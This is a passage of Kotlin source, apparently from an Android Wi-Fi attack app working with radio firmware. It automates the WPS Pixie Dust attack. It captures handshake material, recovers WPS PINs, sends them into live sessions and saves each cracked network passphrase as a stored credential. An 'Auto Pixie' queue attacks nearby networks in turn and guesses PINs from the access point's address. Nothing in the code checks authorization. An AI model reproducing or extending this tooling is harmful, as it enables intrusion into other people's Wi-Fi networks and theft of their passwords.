                    appendLog("WPS Pixie: $message", level = LogLevel.ERROR)
                    failCurrentAutoPixieTarget(message)
                    return@launch
                }
                logWpsPixieLive(
                    "Candidate PIN accepted by firmware; waiting for M5-M8.",
                )
                return@launch
            }
            logWpsPixieLive("Recovered PIN ${recovered.pin}; continuing the active WPS session.")
            appendLog("WPS Pixie: recovered PIN ${recovered.pin}; continuing M4-M8 on the active session.")
            upsertWpsPinImpl(
                WpsPinRecord(
                    bssid = target.bssid,
                    ssid = target.ssid,
                    pin = recovered.pin,
                    source = WpsPinSource.PIXIE,
                    verified = false,
                    lastResult = WpsPinAttemptResult.WRONG_PIN,
                    updatedAt = timestampNow(),
                ),
            )
            _wpsPixieLive.update {
                it.copy(
                    running = true,
                    recoveredPin = recovered.pin,
                    candidatePin = recovered.pin,
                    candidateSource = WpsPinSource.PIXIE,
                    stage = "continuing",
                    retryCountdownSeconds = null,
                    message = "Sending recovered PIN into the active WPS session...",
                )
            }
            markAutoPixiePinRecovered(recovered.pin)
            val activeSession = session
            val runId = _wpsPixieLive.value.runId
            if (activeSession == null || runId.isNullOrBlank()) {
                val message = "WPS session is no longer available."
                _wpsPixieLive.update {
                    it.copy(running = false, error = message)
                }
                failCurrentAutoPixieTarget(message)
                return@launch
            }
            val response = runCatching {
                activeSession.sendCommand(
                    "WPS_PIXIE_CONTINUE",
                    JSONObject().apply {
                        put("run_id", runId)
                        put("pin", recovered.pin)
                        put("pin_source", "pixie")
                    },
                    timeoutMs = 5_000,
                )
            }.getOrNull()
            if (response?.optBoolean("ok") != true) {
                val code = response?.optString("error").orEmpty().ifBlank {
                    response?.optString("msg").orEmpty()
                }
                val message = code.ifBlank { "Firmware did not continue the active WPS session." }
                _wpsPixieLive.update {
                    it.copy(running = false, stage = "error", error = message)
                }
                appendLog("WPS Pixie: $message", level = LogLevel.ERROR)
                failCurrentAutoPixieTarget(message)
                return@launch
            }
            logWpsPixieLive("Recovered PIN accepted by firmware; waiting for M5-M8.")
        } catch (cancelled: CancellationException) {
            throw cancelled
        } catch (error: Throwable) {
            val message = error.message ?: error.javaClass.simpleName
            _wpsPixieLive.update {
                it.copy(running = false, error = message)
            }
            failCurrentAutoPixieTarget(message)
        }
    }
}

private fun MainViewModel.mainThreadMaterialWithAuthKey(
    material: WpsPixieCapturedMaterial,
): WpsPixieMaterial {
    val authKey = wpsPixieLiveAuthKeyCache[
        material.eNonce.joinToString("") { "%02x".format(it) }
    ] ?: error("Missing AuthKey for captured material")
    return material.withAuthKey(authKey)
}

private fun MainViewModel.armWpsPixiePrepareWatchdog(runId: String?) {
    if (runId.isNullOrBlank()) return
    wpsPixiePrepareWatchdogJob?.cancel()
    wpsPixiePrepareWatchdogJob = scope.launch {
        delay(WPS_PIXIE_PREPARE_FALLBACK_TIMEOUT_MS)
        val current = _wpsPixieLive.value
        if (current.runId != runId || !current.running || current.stage != "prepare") {
            return@launch
        }
        val message = "Firmware radio setup did not respond within 15 seconds."
        _wpsPixieLive.update { state ->
            if (state.runId != runId || !state.running || state.stage != "prepare") {
                state
            } else {
                state.copy(
                    running = false,
                    stage = "start_timeout",
                    message = message,
                    error = message,
                    locked = false,
                    retryCountdownSeconds = null,
                )
            }
        }
        logWpsPixieLive("ERROR: $message")
        appendLog("WPS Pixie: $message", level = LogLevel.ERROR)
        failCurrentAutoPixieTarget(message)
        val activeSession = session
        if (activeSession != null) {
            runCatching {
                activeSession.sendCommand(
                    "WPS_PIXIE_STOP",
                    JSONObject().put("run_id", runId),
                    timeoutMs = 5_000,
                )
            }
        }
    }
}

private fun MainViewModel.armWpsPixieM1Watchdog(runId: String?) {
    if (runId.isNullOrBlank()) return
    wpsPixieM1WatchdogJob?.cancel()
    wpsPixieM1WatchdogJob = scope.launch {
        delay(WPS_PIXIE_M1_FALLBACK_TIMEOUT_MS)
        val current = _wpsPixieLive.value
        if (current.runId != runId || !current.running || current.stage != "identity") {
            return@launch
        }
        val message = "No M1 received within 10 seconds; retry after the AP settles."
        _wpsPixieLive.update { state ->
            if (state.runId != runId || !state.running || state.stage != "identity") {
                state
            } else {
                state.copy(
                    running = false,
                    stage = "m1_timeout",
                    message = message,
                    error = message,
                    locked = false,
                    retryCountdownSeconds = null,
                )
            }
        }
        logWpsPixieLive("ERROR: $message")
        appendLog("WPS Pixie: $message", level = LogLevel.ERROR)
        failCurrentAutoPixieTarget(message)
        val activeSession = session
        if (activeSession != null) {
            runCatching {
                activeSession.sendCommand(
                    "WPS_PIXIE_STOP",
                    JSONObject().put("run_id", runId),
                    timeoutMs = 5_000,
                )
            }
        }
    }
}

private fun MainViewModel.parseWpsPixieMaterialEvent(event: JSONObject): WpsPixieCapturedMaterial? {
    return runCatching {
        val material = WpsPixieCapturedMaterial(
            pke = WpsPixieMaterial.hexToBytes(event.optString("pke")),
            pkr = WpsPixieMaterial.hexToBytes(event.optString("pkr")),
            eNonce = WpsPixieMaterial.hexToBytes(event.optString("e_nonce")),
            rNonce = WpsPixieMaterial.hexToBytes(event.optString("r_nonce")),
            eHash1 = WpsPixieMaterial.hexToBytes(event.optString("e_hash1")),
            eHash2 = WpsPixieMaterial.hexToBytes(event.optString("e_hash2")),
            bssid = event.optString("bssid").ifBlank { null },
            ssid = event.optString("ssid").ifBlank { null },
            channel = event.optInt("channel", 0).takeIf { it > 0 },
        ).also { it.validate() }
        wpsPixieLiveAuthKeyCache[
            material.eNonce.joinToString("") { "%02x".format(it) }
        ] = WpsPixieMaterial.hexToBytes(event.optString("auth_key"))
        material
    }.getOrNull()
}

private fun MainViewModel.saveWpsPixieSuccessImpl(target: NetworkTarget, pin: String, psk: String) {
    upsertWpsPinImpl(
        WpsPinRecord(
            bssid = target.bssid,
            ssid = target.ssid,
            pin = pin,
            source = WpsPinSource.PIXIE,
            verified = true,
            lastResult = WpsPinAttemptResult.OK,
            updatedAt = timestampNow(),
        ),
    )
    val session = CredentialSession(
        id = "wps_pixie_${System.currentTimeMillis()}",
        source = CredentialSource.WPS_PIXIE,
        ssid = target.ssid.ifBlank { "(hidden)" },
        bssid = target.bssid,
        channel = target.channel,
        startedAt = timestampNow(),
        endedAt = timestampNow(),
        pcapPath = null,
        credentials = listOf(
            CapturedCredential(
                value = psk,
                capturedAt = timeHmNow(),
                status = CredentialStatus.CORRECT,
                source = CredentialSource.WPS_PIXIE,
                details = mapOf(
                    "wps_pin" to pin,
                    "security" to target.security,
                ),
            ),
        ),
    )
    synchronized(credentialLock) {
        upsertCredentialSessionLocked(session)
    }
    appendLog(
        "WPS Pixie: saved PSK for ${target.ssid} (${target.bssid}) with PIN $pin.",
        level = LogLevel.SUCCESS,
    )
}


private data class ResolvedWpsPixieCandidate(
    val pin: String,
    val source: WpsPinSource,
    val stored: WpsPinRecord?,
    val generated: String?,
)

private const val WPS_PIXIE_AUTO_TARGET_TIMEOUT_MS = 120_000L

private fun MainViewModel.scheduleAutoPixieTerminalFallback() {
    val state = _wpsPixieLive.value
    if (!state.autoPixieRunning) return
    val runId = state.runId
    wpsPixieAutoTerminalFallbackJob?.cancel()
    wpsPixieAutoTerminalFallbackJob = scope.launch {
        delay(2_000)
        wpsPixieAutoTerminalFallbackJob = null
        val current = _wpsPixieLive.value
        if (current.autoPixieRunning &&
            current.runId == runId &&
            !current.running &&
            current.autoPixieTargets.any {
                it.status == WpsPixieAutoTargetStatus.RUNNING ||
                    it.status == WpsPixieAutoTargetStatus.PIN_RECOVERED
            }
        ) {
            failCurrentAutoPixieTarget(
                "Firmware completed without a usable result; continuing queue.",
            )
        }
    }
}

private fun MainViewModel.armAutoPixieTargetWatchdog(bssid: String) {
    wpsPixieAutoTargetWatchdogJob?.cancel()
    wpsPixieAutoTargetWatchdogJob = scope.launch {
        delay(WPS_PIXIE_AUTO_TARGET_TIMEOUT_MS)
        wpsPixieAutoTargetWatchdogJob = null
        val current = _wpsPixieLive.value
        val active = current.autoPixieTargets.firstOrNull {
            it.status == WpsPixieAutoTargetStatus.RUNNING ||
                it.status == WpsPixieAutoTargetStatus.PIN_RECOVERED
        }
        if (current.autoPixieRunning &&
            active?.target?.bssid.equals(bssid, ignoreCase = true)
        ) {
            _wpsPixieLive.update {
                it.copy(
                    running = false,
                    error = "Auto Pixie target timed out.",
                    stage = "auto-timeout",
                )
            }
            failCurrentAutoPixieTarget("Auto Pixie target timed out.")
        }
    }
}

private fun MainViewModel.resolveWpsPixieCandidate(
    target: NetworkTarget,
): ResolvedWpsPixieCandidate {
    val stored = _wpsPins.value.firstOrNull {
        it.bssid.equals(target.bssid, ignoreCase = true) &&
            it.lastResult != WpsPinAttemptResult.LOCKED
    }
    val generated = WpsPinGenerator.getLikely(target.bssid)
    val pin = stored?.pin ?: generated ?: "12345670"
    val source = when {
        stored != null && stored.verified -> WpsPinSource.STORED
        stored != null -> stored.source
        generated != null -> WpsPinSource.GENERATED
        else -> WpsPinSource.GENERATED
    }
    return ResolvedWpsPixieCandidate(pin, source, stored, generated)
}

private fun MainViewModel.updateCurrentAutoPixieTarget(
    status: WpsPixieAutoTargetStatus? = null,
    message: String? = null,
    pin: String? = null,
    psk: String? = null,
) {
    _wpsPixieLive.update { state ->
        if (!state.autoPixieRunning) return@update state
        val index = state.autoPixieTargets.indexOfFirst {
            it.status == WpsPixieAutoTargetStatus.RUNNING ||
                it.status == WpsPixieAutoTargetStatus.PIN_RECOVERED
        }
        if (index < 0) return@update state
        val updated = state.autoPixieTargets.toMutableList()
        val existing = updated[index]
        updated[index] = existing.copy(
            status = status ?: existing.status,
            message = message ?: existing.message,
            pin = pin ?: existing.pin,
            psk = psk ?: existing.psk,
        )
        state.copy(autoPixieTargets = updated)
    }
}

private fun MainViewModel.startNextAutoPixieTarget() {
    val state = _wpsPixieLive.value
    if (!state.autoPixieRunning) return
    val queueIndex = state.autoPixieTargets.indexOfFirst {
        it.status == WpsPixieAutoTargetStatus.QUEUED
    }
    if (queueIndex < 0) {
        wpsPixieAutoTargetWatchdogJob?.cancel()
        wpsPixieAutoTargetWatchdogJob = null
        wpsPixieAutoTerminalFallbackJob?.cancel()
        wpsPixieAutoTerminalFallbackJob = null
        finishAutoPixieQueue()
        return
    }
    val queued = state.autoPixieTargets[queueIndex]
    val target = queued.target
    val candidate = resolveWpsPixieCandidate(target)
    val latest = _wpsPixieLive.value
    if (!latest.autoPixieRunning) return
    val currentIndex = latest.autoPixieTargets.indexOfFirst {
        it.target.bssid.equals(target.bssid, ignoreCase = true) &&
            it.status == WpsPixieAutoTargetStatus.QUEUED
    }
    if (currentIndex < 0) return
    _wpsPixieLive.update { current ->
        val index = current.autoPixieTargets.indexOfFirst {
            it.target.bssid.equals(target.bssid, ignoreCase = true) &&
                it.status == WpsPixieAutoTargetStatus.QUEUED
        }
        if (index < 0 || !current.autoPixieRunning) {
            current
        } else {
            val updated = current.autoPixieTargets.toMutableList()
            updated[index] = updated[index].copy(
                status = WpsPixieAutoTargetStatus.RUNNING,
                message = "Running · ${candidate.source.name.lowercase()} PIN",
            )
            current.copy(
                autoPixieTargets = updated,
                selectedTarget = target,
                candidatePin = candidate.pin,
                candidateSource = candidate.source,
                material = null,
                firstHalfValid = null,
                recoveredPin = null,
                psk = null,
                error = null,
                locked = false,
                stage = "auto-starting",
                message = "Auto Pixie: starting ${target.ssid.ifBlank { "(hidden)" }}.",
                autoRetryUsed = false,
                lastAttemptCaptureOnly = candidate.source == WpsPinSource.GENERATED,
                retryCountdownSeconds = null,
                runId = null,
            )
        }
    }
    logWpsPixieLive(
        "Auto Pixie: running ${target.ssid.ifBlank { "(hidden)" }} (${target.bssid}) " +
            "at ${target.rssi} dBm with ${candidate.source.name.lowercase()} PIN.",
    )
    armAutoPixieTargetWatchdog(target.bssid)
    startWpsPixieLiveAttemptImpl()
}

private fun MainViewModel.markAutoPixiePinRecovered(pin: String) {
    updateCurrentAutoPixieTarget(
        status = WpsPixieAutoTargetStatus.PIN_RECOVERED,
        message = "PIN recovered · continuing M4-M8",
        pin = pin,
    )
}

private fun MainViewModel.failCurrentAutoPixieTarget(message: String) {
    val state = _wpsPixieLive.value
    if (!state.autoPixieRunning) return
    val index = state.autoPixieTargets.indexOfFirst {
        it.status == WpsPixieAutoTargetStatus.RUNNING ||
            it.status == WpsPixieAutoTargetStatus.PIN_RECOVERED
    }
    if (index < 0) return
    val target = state.autoPixieTargets[index].target
    var markedFailed = false
    _wpsPixieLive.update { current ->
        if (!current.autoPixieRunning) return@update current
        val currentIndex = current.autoPixieTargets.indexOfFirst {
            it.status == WpsPixieAutoTargetStatus.RUNNING ||
                it.status == WpsPixieAutoTargetStatus.PIN_RECOVERED
        }
        if (currentIndex < 0) return@update current
        markedFailed = true
        val updated = current.autoPixieTargets.toMutableList()
        updated[currentIndex] = updated[currentIndex].copy(
            status = WpsPixieAutoTargetStatus.FAILED,
            message = message,
        )
        current.copy(
            autoPixieTargets = updated,
            stage = "auto-next",
            message = "Auto Pixie: ${target.ssid.ifBlank { "(hidden)" }} failed; continuing queue.",
            retryCountdownSeconds = null,
        )
    }
    if (!markedFailed) return
    logWpsPixieLive(
        "Auto Pixie: ${target.ssid.ifBlank { "(hidden)" }} failed: $message",
    )
    appendLog(
        "WPS Pixie: Auto Pixie target ${target.bssid} failed: $message",
        level = LogLevel.ERROR,
    )
    wpsPixieAutoTerminalFallbackJob?.cancel()
    wpsPixieAutoTerminalFallbackJob = null
    wpsPixieAutoTargetWatchdogJob?.cancel()
    wpsPixieAutoTargetWatchdogJob = null
    wpsPixieAutoAdvanceJob?.cancel()
    wpsPixieAutoAdvanceJob = scope.launch {
        delay(800)
        wpsPixieAutoAdvanceJob = null
        startNextAutoPixieTarget()
    }
}

private fun MainViewModel.completeAutoPixieWithPsk(pin: String, psk: String) {
    val state = _wpsPixieLive.value
    if (!state.autoPixieRunning) return
    wpsPixieAutoAdvanceJob?.cancel()
    wpsPixieAutoAdvanceJob = null
    wpsPixieAutoTerminalFallbackJob?.cancel()
    wpsPixieAutoTerminalFallbackJob = null
    wpsPixieAutoTargetWatchdogJob?.cancel()
    wpsPixieAutoTargetWatchdogJob = null
    _wpsPixieLive.update { current ->
        if (!current.autoPixieRunning) return@update current
        val index = current.autoPixieTargets.indexOfFirst {
            it.status == WpsPixieAutoTargetStatus.RUNNING ||
                it.status == WpsPixieAutoTargetStatus.PIN_RECOVERED
        }
        if (index < 0) return@update current
        val updated = current.autoPixieTargets.mapIndexed { itemIndex, item ->
            if (itemIndex == index) {
                item.copy(
                    status = WpsPixieAutoTargetStatus.PSK_RECOVERED,
                    message = "PSK recovered · saved to Credential Manager",
                    pin = pin,
                    psk = psk,
                )
            } else if (item.status == WpsPixieAutoTargetStatus.QUEUED) {
                item.copy(
                    status = WpsPixieAutoTargetStatus.SKIPPED,
                    message = "Not attempted · stopped after first PSK recovery",
                )
            } else {
                item
            }
        }
        current.copy(
            autoPixieTargets = updated,
            autoPixieRunning = false,
            stage = "auto-complete",
            message = "Auto Pixie stopped after the first successful PSK recovery.",
            psk = psk,
            recoveredPin = pin,
            retryCountdownSeconds = null,
            error = null,
        )
    }
    logWpsPixieLive("Auto Pixie: first PSK recovered; remaining targets were not attempted.")
    resumeContinuousScanAfterModuleImpl()
}

private fun MainViewModel.finishAutoPixieQueue() {
    val state = _wpsPixieLive.value
    if (!state.autoPixieRunning) return
    if (state.autoPixieTargets.any {
            it.status == WpsPixieAutoTargetStatus.QUEUED ||
                it.status == WpsPixieAutoTargetStatus.RUNNING ||
                it.status == WpsPixieAutoTargetStatus.PIN_RECOVERED
        }
    ) {
        return
    }
    val recovered = state.autoPixieTargets.count {
        it.status == WpsPixieAutoTargetStatus.PSK_RECOVERED
    }
    val failed = state.autoPixieTargets.count {
        it.status == WpsPixieAutoTargetStatus.FAILED
    }
    val skipped = state.autoPixieTargets.count {
        it.status == WpsPixieAutoTargetStatus.SKIPPED
    }
    val summary = "Auto Pixie finished: $recovered recovered, $failed failed, $skipped skipped."
    _wpsPixieLive.update {
        it.copy(
            autoPixieRunning = false,
            stage = "auto-complete",
            message = summary,
            retryCountdownSeconds = null,
            error = null,
        )
    }
    logWpsPixieLive(summary)
    appendLog("WPS Pixie: $summary")
    resumeContinuousScanAfterModuleImpl()
}

internal fun MainViewModel.clearWpsPixieLiveLogImpl() {
    _wpsPixieLive.update { it.copy(progressLog = emptyList()) }
}

internal fun MainViewModel.resetWpsPixieLiveScreenImpl() {
    if (_wpsPixieLive.value.running) {
        stopWpsPixieLiveAttemptImpl()
    }
    wpsTargetScanJob?.cancel()
    wpsTargetScanJob = null
    if (wifiScanDestination == WifiScanDestination.WPS) {
        wifiScanDestination = null
    }
    wpsPixiePrepareWatchdogJob?.cancel()
    wpsPixiePrepareWatchdogJob = null
    wpsPixieM1WatchdogJob?.cancel()
    wpsPixieM1WatchdogJob = null
    wpsPixieAutoAdvanceJob?.cancel()
    wpsPixieAutoAdvanceJob = null
    wpsPixieLiveJob?.cancel()
    wpsPixieLiveJob = null
    wpsPixieLiveAuthKeyCache.clear()
    _wpsPixieLive.value = WpsPixieLiveUiState()
}
